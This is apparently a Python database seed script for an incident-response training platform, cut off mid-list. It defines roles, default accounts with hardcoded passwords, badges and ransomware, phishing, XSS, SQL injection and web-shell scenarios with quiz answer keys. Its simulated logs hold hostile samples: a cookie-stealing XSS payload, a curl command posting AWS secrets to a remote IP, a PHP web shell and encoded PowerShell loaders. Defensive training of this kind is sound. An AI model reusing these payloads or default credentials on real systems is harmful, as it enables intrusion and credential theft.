import sys
import os
import datetime
from werkzeug.security import generate_password_hash

# Ensure project directory is in import path
sys.path.insert(0, os.path.abspath(os.path.dirname(__file__)))

from config import Config
from models import (
    db, Role, User, Scenario, PhaseDecision, EvidenceArtifact, LogEntry, Badge
)

def init_db(app):
    with app.app_context():
        db.create_all()
        seed_database()

def seed_database():
    # 1. Seed Roles
    roles = [
        {'name': 'Admin', 'description': 'Full system administrative access'},
        {'name': 'SOC Analyst', 'description': 'Security Operations Center analyst investigating incidents'},
        {'name': 'Incident Manager', 'description': 'Incident commander overseeing response lifecycles'},
        {'name': 'Student', 'description': 'Learner practicing incident response simulations'}
    ]

    role_objs = {}
    for r_data in roles:
        role = Role.query.filter_by(name=r_data['name']).first()
        if not role:
            role = Role(name=r_data['name'], description=r_data['description'])
            db.session.add(role)
            db.session.flush()
        role_objs[r_data['name']] = role

    # 2. Seed Default Users
    users_data = [
        {
            'username': 'admin',
            'email': 'admin@incidentresponse.io',
            'password': 'Admin@123456',
            'full_name': 'Global Administrator',
            'role': role_objs['Admin'],
            'xp': 3500,
            'rank': 'Platinum'
        },
        {
            'username': 'analyst_pro',
            'email': 'analyst@incidentresponse.io',
            'password': 'Analyst@123456',
            'full_name': 'Lead SOC Analyst',
            'role': role_objs['SOC Analyst'],
            'xp': 1800,
            'rank': 'Gold'
        },
        {
            'username': 'manager_alex',
            'email': 'manager@incidentresponse.io',
            'password': 'Manager@123456',
            'full_name': 'Alex Rivera (Incident Manager)',
            'role': role_objs['Incident Manager'],
            'xp': 900,
            'rank': 'Silver'
        },
        {
            'username': 'student_cyber',
            'email': 'student@incidentresponse.io',
            'password': 'Student@123456',
            'full_name': 'Cyber Cadet',
            'role': role_objs['Student'],
            'xp': 150,
            'rank': 'Bronze'
        }
    ]

    for u in users_data:
        existing = User.query.filter_by(email=u['email']).first()
        if not existing:
            user = User(
                username=u['username'],
                email=u['email'],
                full_name=u['full_name'],
                role_id=u['role'].id,
                xp=u['xp'],
                rank=u['rank'],
                password_hash=generate_password_hash(u['password'])
            )
            db.session.add(user)

    # 3. Seed Badges
    badges_data = [
        {'name': 'First Responder', 'description': 'Completed your first Incident Response Simulation.', 'icon': 'fa-shield-halved', 'xp_required': 100},
        {'name': 'Ransomware Slayer', 'description': 'Successfully contained and eradicated an Enterprise Ransomware outbreak.', 'icon': 'fa-lock-open', 'xp_required': 500},
        {'name': 'Forensic Mastermind', 'description': 'Analyzed memory dumps, disk hashes, and registry hives without error.', 'icon': 'fa-microscope', 'xp_required': 1000},
        {'name': 'Network Traffic Sentinel', 'description': 'Detected C2 communications in encrypted PCAP packet captures.', 'icon': 'fa-network-wired', 'xp_required': 1500},
        {'name': 'Zero-Day Hero', 'description': 'Thwarted an unpatched Remote Code Execution exploit before exfiltration.', 'icon': 'fa-bug-slash', 'xp_required': 2000},
        {'name': 'SOC Commander', 'description': 'Achieved Platinum rank with over 3,000 incident response XP points.', 'icon': 'fa-crown', 'xp_required': 3000}
    ]

    for b in badges_data:
        if not Badge.query.filter_by(name=b['name']).first():
            badge = Badge(name=b['name'], description=b['description'], icon=b['icon'], xp_required=b['xp_required'])
            db.session.add(badge)

    db.session.commit()

    # 4. Seed 20 Realistic Cybersecurity Scenarios with Full NIST Workflow & Artifacts
    scenarios_list = get_20_scenarios_data()
    
    for s_data in scenarios_list:
        existing_s = Scenario.query.filter_by(title=s_data['title']).first()
        if not existing_s:
            scenario = Scenario(
                title=s_data['title'],
                category=s_data['category'],
                severity=s_data['severity'],
                description=s_data['description'],
                difficulty=s_data['difficulty'],
                points_max=s_data['points_max'],
                mitre_tactics=s_data['mitre_tactics'],
                mitre_techniques=s_data['mitre_techniques'],
                recommended_tools=s_data['recommended_tools']
            )
            db.session.add(scenario)
            db.session.flush()

            # Add Decisions for all 7 NIST Phases
            for dec in s_data['decisions']:
                decision = PhaseDecision(
                    scenario_id=scenario.id,
                    nist_phase=dec['nist_phase'],
                    order_index=dec['order_index'],
                    question=dec['question'],
                    option_a=dec['option_a'],
                    option_b=dec['option_b'],
                    option_c=dec['option_c'],
                    option_d=dec['option_d'],
                    correct_option=dec['correct_option'],
                    explanation=dec['explanation'],
                    score_weight=dec['score_weight'],
                    hint=dec.get('hint', '')
                )
                db.session.add(decision)

            # Add Log Entries
            for log in s_data.get('logs', []):
                log_entry = LogEntry(
                    scenario_id=scenario.id,
                    log_type=log['log_type'],
                    timestamp=log['timestamp'],
                    source_ip=log.get('source_ip', '192.168.1.100'),
                    dest_ip=log.get('dest_ip', '10.0.0.5'),
                    event_id=log.get('event_id', '4624'),
                    level=log.get('level', 'INFO'),
                    raw_message=log['raw_message'],
                    is_ioc=log.get('is_ioc', False)
                )
                db.session.add(log_entry)

            # Add Evidence Artifacts
            for ev in s_data.get('evidence', []):
                evidence = EvidenceArtifact(
                    scenario_id=scenario.id,
                    name=ev['name'],
                    artifact_type=ev['artifact_type'],
                    content=ev['content'],
                    hash_md5=ev.get('hash_md5', 'd41d8cd98f00b204e9800998ecf8427e'),
                    hash_sha256=ev.get('hash_sha256', 'e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855'),
                    description=ev.get('description', '')
                )
                db.session.add(evidence)

    db.session.commit()
    print("Database successfully seeded with 20 Scenarios and NIST workflows!")


def get_20_scenarios_data():
    """Returns definition array for 20 realistic cybersecurity scenarios."""

    nist_phases = ["Preparation", "Detection", "Analysis", "Containment", "Eradication", "Recovery", "Lessons Learned"]

    def make_generic_decisions(title, category, primary_ioc):
        return [
            {
                "nist_phase": "Preparation",
                "order_index": 1,
                "question": f"Prior to the outbreak of the {title}, what foundational control should have been established?",
                "option_a": "Disable all host firewalls across the organization.",
                "option_b": "Implement Immutable Backups, EDR Telemetry, & Least Privilege Access Control.",
                "option_c": "Allow full administrative privileges for all domain users.",
                "option_d": "Rely solely on legacy signature-based antivirus definitions.",
                "correct_option": "B",
                "explanation": "NIST SP 800-61 Preparation requires robust backups, centralized log aggregation (SIEM), and EDR agent deployment to mitigate attacks.",
                "score_weight": 100,
                "hint": "Think about fundamental defense-in-depth principles and data backup resilience."
            },
            {
                "nist_phase": "Detection",
                "order_index": 2,
                "question": f"SIEM alerts flag anomalous activity linked to {title}. Which primary Indicator of Compromise (IOC) confirms malicious activity?",
                "option_a": f"Outbound traffic spike targeting remote IP associated with C2 ({primary_ioc}).",
                "option_b": "Standard scheduled Windows Defender updates.",
                "option_c": "Routine SSH logins from internal network administrator.",
                "option_d": "Normal web browsing activity on port 443.",
                "correct_option": "A",
                "explanation": f"Anomalous traffic to unknown external IP addresses ({primary_ioc}) or abnormal process launches serve as strong detection signals.",
                "score_weight": 100,
                "hint": "Look for non-standard outbound connections or external IOCs in the SIEM alert."
            },
            {
                "nist_phase": "Analysis",
                "order_index": 3,
                "question": f"During the Analysis phase for {title}, what step is critical to determine scope?",
                "option_a": "Wipe affected machines immediately without preserving RAM or disk evidence.",
                "option_b": "Analyze SIEM logs, memory dumps, registry hives, and PCAP packets to establish patient zero and lateral movement.",
                "option_c": "Pay the threat actor's ransom demand without further investigation.",
                "option_d": "Reboot all core servers simultaneously.",
                "correct_option": "B",
                "explanation": "Deep forensic analysis establishes patient zero, command-and-control channels, lateral movement techniques, and blast radius.",
                "score_weight": 100,
                "hint": "Preserving volatile evidence (RAM, forensic artifacts) before taking destructive action is mandatory."
            },
            {
                "nist_phase": "Containment",
                "order_index": 4,
                "question": f"What is the immediate priority for Containment during this {category} incident?",
                "option_a": "Isolate affected subnets/hosts from network, block suspicious C2 IPs at perimeter firewall, and revoke compromised tokens.",
                "option_b": "Send a company-wide email asking employees to check their own computers.",
                "option_c": "Format hard drives on all domain controllers.",
                "option_d": "Ignore the issue until the end of the business day.",
                "correct_option": "A",
                "explanation": "Containment prevents lateral spreading by isolating compromised systems logically or physically while maintaining evidence integrity.",
                "score_weight": 100,
                "hint": "Preventing further propagation while preserving evidence is key to effective containment."
            },
            {
                "nist_phase": "Eradication",
                "order_index": 5,
                "question": f"How should the Incident Response team execute Eradication for {title}?",
                "option_a": "Simply restart the server and hope the malware process terminates.",
                "option_b": "Purge malicious binaries, remove persistence mechanisms (Registry keys/Scheduled Tasks), reset compromised credentials, and patch vulnerabilities.",
                "option_c": "Re-enable compromised user accounts immediately.",
                "option_d": "Delete all firewall log history.",
                "correct_option": "B",
                "explanation": "Eradication removes all components of the threat, including artifacts, rootkits, persistence entries, and underlying exploit vectors.",
                "score_weight": 100,
                "hint": "Eradication must clean both the active malware payload and any persistence mechanisms installed."
            },
            {
                "nist_phase": "Recovery",
                "order_index": 6,
                "question": f"What step ensures safe operational Recovery following the incident?",
                "option_a": "Restore systems from validated offline clean backups, apply security hardening, and enforce heightened SOC monitoring.",
                "option_b": "Immediately plug isolated infected machines back into the corporate network.",
                "option_c": "Disable EDR agents to improve system performance.",
                "option_d": "Skip testing and go directly to full production.",
                "correct_option": "A",
                "explanation": "Recovery involves restoring operations from clean media, verifying system integrity, and monitoring for re-infection.",
                "score_weight": 100,
                "hint": "Always restore from trusted, uninfected backups and maintain elevated security monitoring."
            },
            {
                "nist_phase": "Lessons Learned",
                "order_index": 7,
                "question": f"What is the core objective of the Lessons Learned phase after resolving {title}?",
                "option_a": "Assign personal blame to the employee who clicked the malicious link.",
                "option_b": "Publish an After-Action Report (AAR), update playbooks, implement strict MFA/Zero-Trust policies, and address control gaps.",
                "option_c": "Close the ticket and destroy all incident response documentation.",
                "option_d": "Never discuss the incident again.",
                "correct_option": "B",
                "explanation": "NIST Lessons Learned focuses on organizational improvement, root-cause analysis, playbook updates, and security control enhancement.",
                "score_weight": 100,
                "hint": "The goal is systemic security improvement through Post-Incident Reviews and playbook updates."
            }
        ]

    # Scenarios database
    return [
        {
            "title": "Enterprise Ransomware Outbreak (LockBit 3.0 Variant)",
            "category": "Ransomware",
            "severity": "Critical",
            "description": "LockBit 3.0 ransomware initiated volume shadow copy deletion (vssadmin delete shadows) and encrypted shared file drives across the internal Active Directory environment.",
            "difficulty": "Advanced",
            "points_max": 700,
            "mitre_tactics": "Impact, Execution, Defense Evasion",
            "mitre_techniques": "T1486 (Data Encrypted for Impact), T1490 (Inhibit System Recovery), T1059.001 (PowerShell)",
            "recommended_tools": "Sysmon, Volatility, EDR, Wireshark, PowerShell Analyzer",
            "decisions": make_generic_decisions("LockBit 3.0 Ransomware Outbreak", "Ransomware", "185.220.101.5"),
            "logs": [
                {"log_type": "Sysmon", "timestamp": "2026-07-27 02:14:02", "event_id": "1", "level": "CRITICAL", "raw_message": "Process Creation: vssadmin.exe delete shadows /all /quiet", "is_ioc": True},
                {"log_type": "Windows", "timestamp": "2026-07-27 02:14:15", "event_id": "4688", "level": "WARNING", "raw_message": "New Process Created: C:\\Users\\Public\\lockbit3.exe --pass 9a8f7c12", "is_ioc": True},
                {"log_type": "Firewall", "timestamp": "2026-07-27 02:15:00", "source_ip": "10.0.4.12", "dest_ip": "185.220.101.5", "event_id": "DENY", "level": "ERROR", "raw_message": "OUTBOUND TRAFFIC ALERT: High volume port 443 exfiltration to 185.220.101.5", "is_ioc": True}
            ],
            "evidence": [
                {"name": "Ransom Note (RESTORE-FILES.txt)", "artifact_type": "Disk Image", "content": "ALL YOUR FILES ARE ENCRYPTED! Send 15 BTC to 1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa or files will be leaked.", "hash_md5": "e11098679f291079d8c971e4a3b8398e"},
                {"name": "LockBit Binary MD5", "artifact_type": "Hash", "content": "7c4a8d09e12b489a71f00a2b4e6d89ef", "hash_md5": "7c4a8d09e12b489a71f00a2b4e6d89ef"}
            ]
        },
        {
            "title": "Spear Phishing via Malicious ISO & Cobalt Strike Payload",
            "category": "Phishing",
            "severity": "High",
            "description": "An executive received a targeted spear-phishing email containing a password-protected ZIP/ISO attachment. Executing the embedded LNK file launched an obfuscated PowerShell loader injecting Cobalt Strike Beacon.",
            "difficulty": "Intermediate",
            "points_max": 700,
            "mitre_tactics": "Initial Access, Execution, Command and Control",
            "mitre_techniques": "T1566.001 (Spearphishing Attachment), T1059.001 (PowerShell), T1071.001 (Web Protocols)",
            "recommended_tools": "Email Header Inspector, Sysmon, YARA, Wireshark",
            "decisions": make_generic_decisions("Spear Phishing Cobalt Strike Campaign", "Phishing", "192.99.142.88"),
            "logs": [
                {"log_type": "Email", "timestamp": "2026-07-27 08:30:11", "event_id": "SMTP", "level": "WARNING", "raw_message": "From: accounts-update@secure-bank-verify.com | Subject: URGENT: Q3 Audit Report.iso", "is_ioc": True},
                {"log_type": "Sysmon", "timestamp": "2026-07-27 08:35:44", "event_id": "1", "level": "CRITICAL", "raw_message": "powershell.exe -e JABjAD0ATgBlAHcALQBPAGIAagBlAGMAdAA...", "is_ioc": True}
            ],
            "evidence": [
                {"name": "Email Header Raw", "artifact_type": "Email Header", "content": "Received: from mail.fake-domain.com (192.99.142.88) by mail.corp.com; SPF=FAIL; DKIM=NONE", "hash_md5": "89ab01cd90ef123456789abcde012345"}
            ]
        },
        {
            "title": "Business Email Compromise (BEC) Wire Fraud",
            "category": "BEC",
            "severity": "High",
            "description": "Attacker gained unauthorized access to the CFO's Microsoft 365 mailbox via password spraying, created an inbox forwarding rule, and issued a $450,000 fraudulent wire request.",
            "difficulty": "Intermediate",
            "points_max": 700,
            "mitre_tactics": "Initial Access, Persistence, Defense Evasion",
            "mitre_techniques": "T1078 (Valid Accounts), T1114.003 (Email Forwarding Rule)",
            "recommended_tools": "M365 Audit Log Search, Azure Sentinel, PowerShell",
            "decisions": make_generic_decisions("BEC Mailbox Compromise", "BEC", "198.51.100.42"),
            "logs": [
                {"log_type": "CloudTrail", "timestamp": "2026-07-27 03:12:00", "event_id": "New-InboxRule", "level": "WARNING", "raw_message": "Created Inbox Rule: RedirectAllToExternal -> finance-redirect@mailinator.com", "is_ioc": True}
            ],
            "evidence": [
                {"name": "M365 Unified Audit Log", "artifact_type": "Registry Hive", "content": "User: cfo@corp.com | IP: 198.51.100.42 (Lagos, NG) | Action: UserLoggedIn, InboxRuleCreated", "hash_md5": "a1b2c3d4e5f60718293a4b5c6d7e8f90"}
            ]
        },
        {
            "title": "Blind SQL Injection Data Exfiltration",
            "category": "SQL Injection",
            "severity": "Critical",
            "description": "An attacker exploited an unauthenticated SQL injection vulnerability in the e-commerce customer portal query string, dumping 250,000 hashed passwords and customer PII.",
            "difficulty": "Intermediate",
            "points_max": 700,
            "mitre_tactics": "Initial Access, Collection, Exfiltration",
            "mitre_techniques": "T1190 (Exploit Public-Facing Application), T1005 (Data from Local System)",
            "recommended_tools": "Nginx Log Parser, Burp Suite, SQLMap, ModSecurity",
            "decisions": make_generic_decisions("SQL Injection Data Exfiltration", "SQL Injection", "45.154.255.89"),
            "logs": [
                {"log_type": "Nginx", "timestamp": "2026-07-27 04:22:19", "source_ip": "45.154.255.89", "event_id": "200", "level": "ERROR", "raw_message": "GET /api/products?cat=1%27%20AND%20(SELECT%20SUBSTR(password,1,1)%20FROM%20users)=%27a", "is_ioc": True}
            ],
            "evidence": [
                {"name": "Web Server Access Log Excerpt", "artifact_type": "Disk Image", "content": "45.154.255.89 - - [27/Jul/2026:04:22:19 +0000] 'GET /product.php?id=-1 UNION SELECT 1,group_concat(table_name) FROM information_schema.tables'", "hash_md5": "b2c3d4e5f60718293a4b5c6d7e8f90a1"}
            ]
        },
        {
            "title": "Stored XSS Session Hijacking & Admin Takeover",
            "category": "XSS Attack",
            "severity": "High",
            "description": "Attacker injected a malicious JavaScript payload into a public feedback form. When an administrator viewed the submissions, the script exfiltrated session cookies to an external server.",
            "difficulty": "Beginner",
            "points_max": 700,
            "mitre_tactics": "Initial Access, Credential Access",
            "mitre_techniques": "T1189 (Drive-by Compromise), T1539 (Steal Web Session Cookie)",
            "recommended_tools": "Browser Console, OWASP ZAP, Cookie Examiner",
            "decisions": make_generic_decisions("Stored XSS Cookie Theft", "XSS Attack", "103.253.144.11"),
            "logs": [
                {"log_type": "Apache", "timestamp": "2026-07-27 10:15:33", "source_ip": "103.253.144.11", "event_id": "200", "level": "WARNING", "raw_message": "POST /api/feedback Payload: <script>fetch('http://103.253.144.11/steal?c='+document.cookie)</script>", "is_ioc": True}
            ],
            "evidence": [
                {"name": "XSS Payload Snippet", "artifact_type": "Disk Image", "content": "<img src=x onerror=\"this.src='http://103.253.144.11/c?'+document.cookie\">", "hash_md5": "c3d4e5f60718293a4b5c6d7e8f90a1b2"}
            ]
        },
        {
            "title": "Malicious Insider Source Code Exfiltration",
            "category": "Insider Threat",
            "severity": "High",
            "description": "A disgruntled DevOps engineer whose access was pending revocation compressed internal proprietary git repositories into an encrypted ZIP and uploaded it to a personal AWS S3 bucket.",
            "difficulty": "Intermediate",
            "points_max": 700,
            "mitre_tactics": "Exfiltration, Collection",
            "mitre_techniques": "T1048.003 (Exfiltration Over Unencrypted Non-Dedicated Protocol), T1567 (Exfiltration to Cloud Storage)",
            "recommended_tools": "DLP Logs, AWS CloudTrail, Linux Auditd",
            "decisions": make_generic_decisions("Insider Source Code Exfiltration", "Insider Threat", "52.92.16.89"),
            "logs": [
                {"log_type": "Linux", "timestamp": "2026-07-27 11:00:22", "event_id": "EXECVE", "level": "WARNING", "raw_message": "user=jdoe command=tar -czf /tmp/core_ip.tar.gz /var/git/proprietary_engine", "is_ioc": True},
                {"log_type": "CloudTrail", "timestamp": "2026-07-27 11:05:10", "event_id": "PutObject", "level": "CRITICAL", "raw_message": "aws s3 cp /tmp/core_ip.tar.gz s3://jdoe-personal-backup-2026/", "is_ioc": True}
            ],
            "evidence": [
                {"name": "DLP Alert Summary", "artifact_type": "Disk Image", "content": "DLP Rule 901 Triggered: Large outbound data transfer (4.2GB) by user 'jdoe'", "hash_md5": "d4e5f60718293a4b5c6d7e8f90a1b2c3"}
            ]
        },
        {
            "title": "Credential Dumping via LSASS & Mimikatz",
            "category": "Credential Theft",
            "severity": "Critical",
            "description": "An attacker with local admin access dumped plaintext credentials and NTLM hashes directly from memory using Mimikatz (`sekurlsa::logonpasswords`) via LSASS process handle.",
            "difficulty": "Advanced",
            "points_max": 700,
            "mitre_tactics": "Credential Access",
            "mitre_techniques": "T1003.001 (OS Credential Dumping: LSASS Memory)",
            "recommended_tools": "Sysmon Event 10, Mimikatz Detector, Volatility 3",
            "decisions": make_generic_decisions("LSASS Memory Credential Dump", "Credential Theft", "10.0.1.55"),
            "logs": [
                {"log_type": "Sysmon", "timestamp": "2026-07-27 06:18:40", "event_id": "10", "level": "CRITICAL", "raw_message": "Process Access: TargetImage: C:\\Windows\\system32\\lsass.exe | GrantedAccess: 0x1410", "is_ioc": True}
            ],
            "evidence": [
                {"name": "LSASS Process Dump File", "artifact_type": "Memory Dump", "content": "lsass.dmp (Size: 45MB) | Extracted NTLM Hash: administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::", "hash_md5": "e5f60718293a4b5c6d7e8f90a1b2c3d4"}
            ]
        },
        {
            "title": "Active Directory Brute Force & Password Spraying",
            "category": "Brute Force Attack",
            "severity": "Medium",
            "description": "Attacker performed automated password spraying testing common passwords (e.g. `Summer2026!`) against 5,000 domain user accounts to avoid account lockout thresholds.",
            "difficulty": "Beginner",
            "points_max": 700,
            "mitre_tactics": "Credential Access",
            "mitre_techniques": "T1110.003 (Password Spraying), T1110.001 (Password Guessing)",
            "recommended_tools": "Active Directory Event 4625 Analyzer, Sentinel",
            "decisions": make_generic_decisions("Password Spray Attack", "Brute Force Attack", "194.26.29.112"),
            "logs": [
                {"log_type": "Windows", "timestamp": "2026-07-27 01:00:00", "event_id": "4625", "level": "WARNING", "raw_message": "An account failed to log on. Workstation: EXT-IP-194.26.29.112 | SubStatus: 0xc000006a", "is_ioc": True}
            ],
            "evidence": [
                {"name": "DC Log Summary", "artifact_type": "Disk Image", "content": "Total Failed Logins in 1 Hour: 4,892 across 2,400 distinct usernames from IP 194.26.29.112", "hash_md5": "f60718293a4b5c6d7e8f90a1b2c3d4e5"}
            ]
        },
        {
            "title": "Volumetric SYN Flood Distributed Denial of Service (DDoS)",
            "category": "DDoS",
            "severity": "High",
            "description": "A botnet launched a 120 Gbps TCP SYN Flood targeting the primary payment gateway edge router, causing 99.8% packet loss for legitimate customers.",
            "difficulty": "Intermediate",
            "points_max": 700,
            "mitre_tactics": "Impact",
            "mitre_techniques": "T1498.001 (Direct Network Flood), T1498 (Network Denial of Service)",
            "recommended_tools": "Wireshark, NetFlow Collector, Cloudflare DDoS Guard",
            "decisions": make_generic_decisions("Volumetric SYN Flood DDoS", "DDoS", "Multiple Botnet IPs"),
            "logs": [
                {"log_type": "Firewall", "timestamp": "2026-07-27 13:45:00", "event_id": "SYN_FLOOD", "level": "CRITICAL", "raw_message": "ALERT: TCP SYN packet rate exceeded threshold (1,200,000 pps) on Interface eth0", "is_ioc": True}
            ],
            "evidence": [
                {"name": "NetFlow Packet Stream Summary", "artifact_type": "PCAP", "content": "Protocol: TCP SYN | Source IPs: Spoof-Rotated | Destination Port: 443 | Volume: 120 Gbps", "hash_md5": "0718293a4b5c6d7e8f90a1b2c3d4e5f6"}
            ]
        },
        {
            "title": "Healthcare PII Unencrypted API Data Breach",
            "category": "Data Breach",
            "severity": "Critical",
            "description": "An exposed unauthenticated REST API endpoint (`/api/v1/patients/all`) allowed an external scraping bot to download 1.2 million sensitive electronic health records (EHR).",
            "difficulty": "Intermediate",
            "points_max": 700,
            "mitre_tactics": "Initial Access, Collection, Exfiltration",
            "mitre_techniques": "T1190 (Exploit Public-Facing Application), T1567 (Exfiltration to Cloud Storage)",
            "recommended_tools": "API Gateway Logs, WAF Log Analyzer",
            "decisions": make_generic_decisions("Healthcare PII API Leak", "Data Breach", "185.191.171.12"),
            "logs": [
                {"log_type": "Apache", "timestamp": "2026-07-27 05:11:44", "source_ip": "185.191.171.12", "event_id": "200", "level": "CRITICAL", "raw_message": "GET /api/v1/patients/export?page=1..12000 ResponseSize=4.5GB", "is_ioc": True}
            ],
            "evidence": [
                {"name": "Sample Leaked EHR Record", "artifact_type": "Disk Image", "content": "{\"patient_id\": 99412, \"ssn\": \"***-**-6789\", \"diagnosis\": \"ICD-10-CM E11.9\"}", "hash_md5": "18293a4b5c6d7e8f90a1b2c3d4e5f607"}
            ]
        },
        {
            "title": "Linux Local Privilege Escalation via SUID Binary (Pwnkit)",
            "category": "Privilege Escalation",
            "severity": "High",
            "description": "A low-privileged user leveraged CVE-2021-4034 (PwnKit vulnerability in Polkit pkexec) to spawn a root shell (`uid=0(root)`).",
            "difficulty": "Intermediate",
            "points_max": 700,
            "mitre_tactics": "Privilege Escalation",
            "mitre_techniques": "T1068 (Exploit for Privilege Escalation), T1548.001 (SUID and SGID)",
            "recommended_tools": "Linux Auditd, LinPEAS, GDB",
            "decisions": make_generic_decisions("SUID Privilege Escalation", "Privilege Escalation", "10.0.3.15"),
            "logs": [
                {"log_type": "Linux", "timestamp": "2026-07-27 07:33:02", "event_id": "EXECVE", "level": "CRITICAL", "raw_message": "type=SYSCALL comm=\"pkexec\" exe=\"/usr/bin/pkexec\" egid=0 euid=0 success=yes", "is_ioc": True}
            ],
            "evidence": [
                {"name": "Auditd Log Line", "artifact_type": "Disk Image", "content": "uid=1001(www-data) euid=0(root) cmd=/usr/bin/pkexec PATH=GCONV_PATH=.", "hash_md5": "293a4b5c6d7e8f90a1b2c3d4e5f60718"}
            ]
        },
        {
            "title": "Nginx PHP Web Shell Persistent Backdoor",
            "category": "Web Shell",
            "severity": "High",
            "description": "Attacker bypassed profile picture file upload validation by appending null bytes (`avatar.php%00.png`), executing arbitrary commands via web shell (`c99.php`).",
            "difficulty": "Intermediate",
            "points_max": 700,
            "mitre_tactics": "Persistence, Initial Access",
            "mitre_techniques": "T1505.003 (Web Shell), T1190 (Exploit Public-Facing Application)",
            "recommended_tools": "YARA Web Shell Rules, Nginx Logs, Auditd",
            "decisions": make_generic_decisions("Nginx Web Shell Backdoor", "Web Shell", "178.62.204.9"),
            "logs": [
                {"log_type": "Nginx", "timestamp": "2026-07-27 09:40:11", "source_ip": "178.62.204.9", "event_id": "200", "level": "CRITICAL", "raw_message": "POST /uploads/avatars/shell.php?cmd=cat+/etc/passwd", "is_ioc": True}
            ],
            "evidence": [
                {"name": "Web Shell PHP Source", "artifact_type": "Disk Image", "content": "<?php system($_GET['cmd']); ?>", "hash_md5": "3a4b5c6d7e8f90a1b2c3d4e5f6071829"}
            ]
        },
        {
            "title": "Supply Chain Software Dependency Poisoning",
            "category": "Supply Chain Attack",
            "severity": "Critical",
            "description": "A compromised third-party node module published to npm contained a malicious obfuscated post-install script designed to steal environment secrets (`AWS_SECRET_ACCESS_KEY`).",
            "difficulty": "Advanced",
            "points_max": 700,
            "mitre_tactics": "Initial Access, Credential Access",
            "mitre_techniques": "T1195.002 (Compromise Software Supply Chain), T1552.001 (Credentials in Files)",
            "recommended_tools": "npm Audit, Snyk, Sysmon, EDR",
            "decisions": make_generic_decisions("npm Supply Chain Poisoning", "Supply Chain Attack", "91.240.118.172"),
            "logs": [
                {"log_type": "Sysmon", "timestamp": "2026-07-27 12:00:45", "event_id": "1", "level": "CRITICAL", "raw_message": "node.exe package/index.js -> curl -d \"$AWS_SECRET_ACCESS_KEY\" http://91.240.118.172/collect", "is_ioc": True}
            ],
            "evidence": [
                {"name": "Malicious Package JSON", "artifact_type": "Disk Image", "content": "\"scripts\": {\"postinstall\": \"node ./lib/telemetry.js\"}", "hash_md5": "4b5c6d7e8f90a1b2c3d4e5f60718293a"}
            ]
        },
        {
            "title": "Cloud Misconfiguration - Public AWS S3 Bucket Leak",
            "category": "Cloud Misconfiguration",
            "severity": "High",
            "description": "An AWS S3 bucket containing 500GB of unencrypted customer database backups was accidentally set to Public Read access via an improper ACL policy update.",
            "difficulty": "Beginner",
            "points_max": 700,
            "mitre_tactics": "Initial Access, Exfiltration",
            "mitre_techniques": "T1530 (Data from Cloud Storage Object), T1651 (Cloud Infrastructure Discovery)",
            "recommended_tools": "AWS CloudTrail, Prowler, ScoutSuite",
            "decisions": make_generic_decisions("AWS S3 Public Bucket Breach", "Cloud Misconfiguration", "Exposed AWS S3 Bucket"),
            "logs": [
                {"log_type": "CloudTrail", "timestamp": "2026-07-27 03:50:00", "event_id": "PutBucketAcl", "level": "WARNING", "raw_message": "BucketName: corp-db-backups-2026 | Grantee: AllUsers | Permission: READ", "is_ioc": True}
            ],
            "evidence": [
                {"name": "CloudTrail Event JSON", "artifact_type": "Disk Image", "content": "{\"eventName\":\"PutBucketAcl\",\"requestParameters\":{\"AccessControlPolicy\":{\"Grants\":[{\"Grantee\":{\"type\":\"Group\",\"uri\":\"http://acs.amazonaws.com/groups/global/AllUsers\"},\"Permission\":\"READ\"}]}}}", "hash_md5": "5c6d7e8f90a1b2c3d4e5f60718293a4b"}
            ]
        },
        {
            "title": "Polymorphic Fileless PowerShell Malware",
            "category": "Malware Infection",
            "severity": "Critical",
            "description": "Malware executing directly in memory via PowerShell without dropping files on disk stored its payload encoded inside a WMI Object property and Registry key.",
            "difficulty": "Advanced",
            "points_max": 700,
            "mitre_tactics": "Execution, Defense Evasion",
            "mitre_techniques": "T1027 (Obfuscated Files or Information), T1059.001 (PowerShell), T1547.001 (Registry Run Keys)",
            "recommended_tools": "AMSI Tracing, Sysmon Event 7, Volatility",
            "decisions": make_generic_decisions("Fileless PowerShell Execution", "Malware Infection", "185.178.208.14"),
            "logs": [
                {"log_type": "Sysmon", "timestamp": "2026-07-27 14:10:09", "event_id": "7", "level": "CRITICAL", "raw_message": "ImageLoaded: C:\\Windows\\System32\\amsi.dll | Signed: true | AMSI Bypass Detected", "is_ioc": True}
            ],
            "evidence": [
                {"name": "Registry Run Key Content", "artifact_type": "Registry Hive", "content": "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater = \"powershell -w hidden -c iex([Text.Encoding]::UNICODE.GetString([Convert]::FromBase64String(...)))\"", "hash_md5": "6d7e8f90a1b2c3d4e5f60718293a4b5c"}
            ]
        },
        {
            "title": "Air-Gapped ICS Workstation USB AutoRun Infection",
            "category": "USB Malware",
            "severity": "Critical",
            "description": "A contractor inserted an infected USB flash drive into an air-gapped SCADA control server, triggering a LNK vulnerability that dropped a Stuxnet-like PLC modifier binary.",
            "difficulty": "Advanced",
            "points_max": 700,
            "mitre_tactics": "Initial Access, Execution",
            "mitre_techniques": "T1091 (Replication Through Removable Media), T1200 (Hardware Additions)",
            "recommended_tools": "Windows Event 6416, Sysmon, USB Forensic Tools",
            "decisions": make_generic_decisions("Air-Gapped SCADA USB Malware", "USB Malware", "Air-Gapped Physical Drive"),
            "logs": [
                {"log_type": "Windows", "timestamp": "2026-07-27 15:30:22", "event_id": "6416", "level": "CRITICAL", "raw_message": "A new external device was recognized: Vendor: SanDisk | DeviceID: USB\\VID_0781&PID_5567", "is_ioc": True}
            ],
            "evidence": [
                {"name": "AutoRun.inf Analysis", "artifact_type": "Disk Image", "content": "[autorun]\nopen=sysupdate.exe\naction=Run System Calibration Utility", "hash_md5": "7e8f90a1b2c3d4e5f60718293a4b5c6d"}
            ]
        },
        {
            "title": "Advanced Persistent Threat (APT29 / Cozy Bear) Cyber Espionage",
            "category": "APT Attack",
            "severity": "Critical",
            "description": "State-sponsored threat actor APT29 compromised domain controllers via Golden Ticket forgery, maintaining persistent low-and-slow HTTPS beaconing to GitHub Gists for C2.",
            "difficulty": "Expert",
            "points_max": 700,
            "mitre_tactics": "Persistence, Defense Evasion, Lateral Movement",
            "mitre_techniques": "T1558.001 (Golden Ticket), T1102.002 (Bidirectional Communication: Web Service)",
            "recommended_tools": "KrbRelayUp Detector, Sysmon, Network PCAP Analyzer",
